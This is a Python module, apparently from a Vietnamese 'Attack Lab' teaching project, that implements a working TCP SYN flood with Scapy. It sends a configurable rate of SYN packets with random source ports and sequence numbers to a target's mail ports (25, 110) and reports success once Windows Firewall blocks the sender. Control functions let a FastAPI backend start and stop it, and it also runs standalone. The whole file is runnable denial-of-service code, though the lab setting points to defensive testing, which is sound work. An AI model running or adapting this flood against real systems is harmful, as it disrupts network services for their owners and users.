# attack_scripts/syn_flood.py
import random
import socket
import threading
import time
from typing import Dict, List, Optional

from scapy.all import IP, TCP, conf

conf.verb = 0  # tắt log thừa của Scapy

syn_flood_state: Dict = {
    "is_running": False,
    "target_ip": "",
    "packets_sent": 0,
    "current_pps": 0,
    "status_message": "Sẵn sàng",
    "blocked_by_firewall": False,
}

_stop_event = threading.Event()
_state_lock = threading.Lock()

FIREWALL_CHECK_INTERVAL = 1.5  # giây — chu kỳ kiểm tra xem Firewall đã chặn IP chưa
CONNECT_TIMEOUT = 0.8


def _set_state(**kwargs) -> None:
    with _state_lock:
        syn_flood_state.update(kwargs)


def _check_port_open(target_ip: str, port: int, timeout: float = CONNECT_TIMEOUT) -> bool:
    """TCP connect thật (bắt tay 3 bước) để biết cổng Mail còn mở hay đã bị
    Windows Defender Firewall của Tiên chặn (connection reset/timeout)."""
    try:
        with socket.create_connection((target_ip, port), timeout=timeout):
            return True
    except OSError:
        return False


def _syn_flood_worker(target_ip: str, target_ports: List[int], packets_per_sec: int) -> None:
    packets_per_sec = max(1, int(packets_per_sec))
    _set_state(
        is_running=True,
        target_ip=target_ip,
        packets_sent=0,
        current_pps=packets_per_sec,
        status_message=f"Đang tấn công SYN Flood vào {target_ip} ({packets_per_sec} gói/giây)...",
        blocked_by_firewall=False,
    )

    # Mở 1 socket L3 duy nhất, tái sử dụng cho toàn vòng lặp (thay vì send() mở socket
    # mới mỗi gói) -> giảm overhead đáng kể trên Windows/Npcap, tránh cạn tài nguyên.
    try:
        sock = conf.L3socket()
    except PermissionError:
        msg = "LỖI QUYỀN: Cần chạy bằng quyền Administrator (Npcap/raw socket) để bắn gói SYN."
        print(f"[✘] {msg}")
        _set_state(is_running=False, status_message=msg)
        return
    except Exception as exc:
        msg = f"Không khởi tạo được socket gửi gói tin (kiểm tra đã cài Npcap chưa): {exc}"
        print(f"[✘] {msg}")
        _set_state(is_running=False, status_message=msg)
        return

    interval = 1.0 / packets_per_sec
    packet_count = 0
    next_tick = time.perf_counter()
    last_check = time.perf_counter()
    blocked = False

    try:
        while not _stop_event.is_set():
            target_port = random.choice(target_ports)
            source_port = random.randint(1024, 65535)
            packet = IP(dst=target_ip) / TCP(
                dport=target_port,
                sport=source_port,
                flags="S",
                seq=random.randint(0, 0xFFFFFFFF),
            )

            try:
                sock.send(packet)
            except Exception as exc:
                msg = f"Lỗi gửi gói tin ở lượt {packet_count}: {exc}"
                print(f"[-] {msg}")
                _set_state(status_message=msg)
                break

            packet_count += 1
            _set_state(packets_sent=packet_count)

            if packet_count % 50 == 0:
                msg = f"Đã bắn {packet_count} gói TCP SYN tới {target_ip} (~{packets_per_sec} gói/s)"
                print(f"[*] {msg}")
                _set_state(status_message=msg)

            now = time.perf_counter()
            if now - last_check >= FIREWALL_CHECK_INTERVAL:
                last_check = now
                if not _check_port_open(target_ip, target_ports[0]):
                    blocked = True
                    msg = f"THÀNH CÔNG! IP đã bị Windows Firewall chặn sau {packet_count} gói SYN."
                    print(f"\n[✔] {msg}")
                    _set_state(blocked_by_firewall=True, status_message=msg)
                    break

            # Bù trừ độ trễ xử lý để giữ đúng tốc độ pps thay vì sleep cố định
            next_tick += interval
            sleep_for = next_tick - time.perf_counter()
            if sleep_for > 0:
                time.sleep(sleep_for)
            else:
                next_tick = time.perf_counter()
    finally:
        try:
            sock.close()
        except Exception:
            pass

    if _stop_event.is_set() and not blocked:
        _set_state(status_message=f"Đã dừng giả lập SYN Flood theo lệnh Admin (Tổng: {packet_count} gói).")

    _set_state(is_running=False)


def start_syn_flood_simulation(
    target_ip: str = "192.168.31.121",
    target_ports: Optional[List[int]] = None,
    packets_per_sec: int = 150,
) -> Dict:
    """Backend FastAPI gọi khi Frontend (Attack Lab) bấm nút Bắt đầu."""
    if syn_flood_state["is_running"]:
        return {"status": "warning", "message": "Kịch bản SYN Flood đang chạy rồi!"}

    if not target_ports:
        target_ports = [25, 110]

    _stop_event.clear()
    thread = threading.Thread(
        target=_syn_flood_worker,
        args=(target_ip, target_ports, packets_per_sec),
        daemon=True,
        name="SynFloodWorker",
    )
    thread.start()
    return {
        "status": "started",
        "message": f"Đã kích hoạt SYN Flood ({packets_per_sec} gói/s) tới {target_ip} cổng {target_ports}",
    }


def stop_syn_flood_simulation() -> Dict:
    """Backend FastAPI gọi khi Frontend bấm nút Dừng."""
    if not syn_flood_state["is_running"]:
        return {"status": "idle", "message": "Không có tiến trình SYN Flood nào đang chạy."}
    _stop_event.set()
    return {"status": "stopping", "message": "Đang gửi tín hiệu dừng SYN Flood..."}


def get_syn_flood_status() -> Dict:
    """Trả về snapshot trạng thái cho Frontend (tránh trả thẳng dict đang bị thread khác sửa)."""
    with _state_lock:
        return dict(syn_flood_state)


# Vẫn hỗ trợ chạy độc lập trực tiếp từ Terminal (yêu cầu quyền Administrator)
if __name__ == "__main__":
    print("[!] Chạy độc lập script SYN Flood (150 gói/s - Nhấn Ctrl+C để dừng)...")
    try:
        _syn_flood_worker("192.168.31.121", [25, 110], packets_per_sec=150)
    except KeyboardInterrupt:
        _stop_event.set()
        print("\n[*] Đã dừng thủ công.")
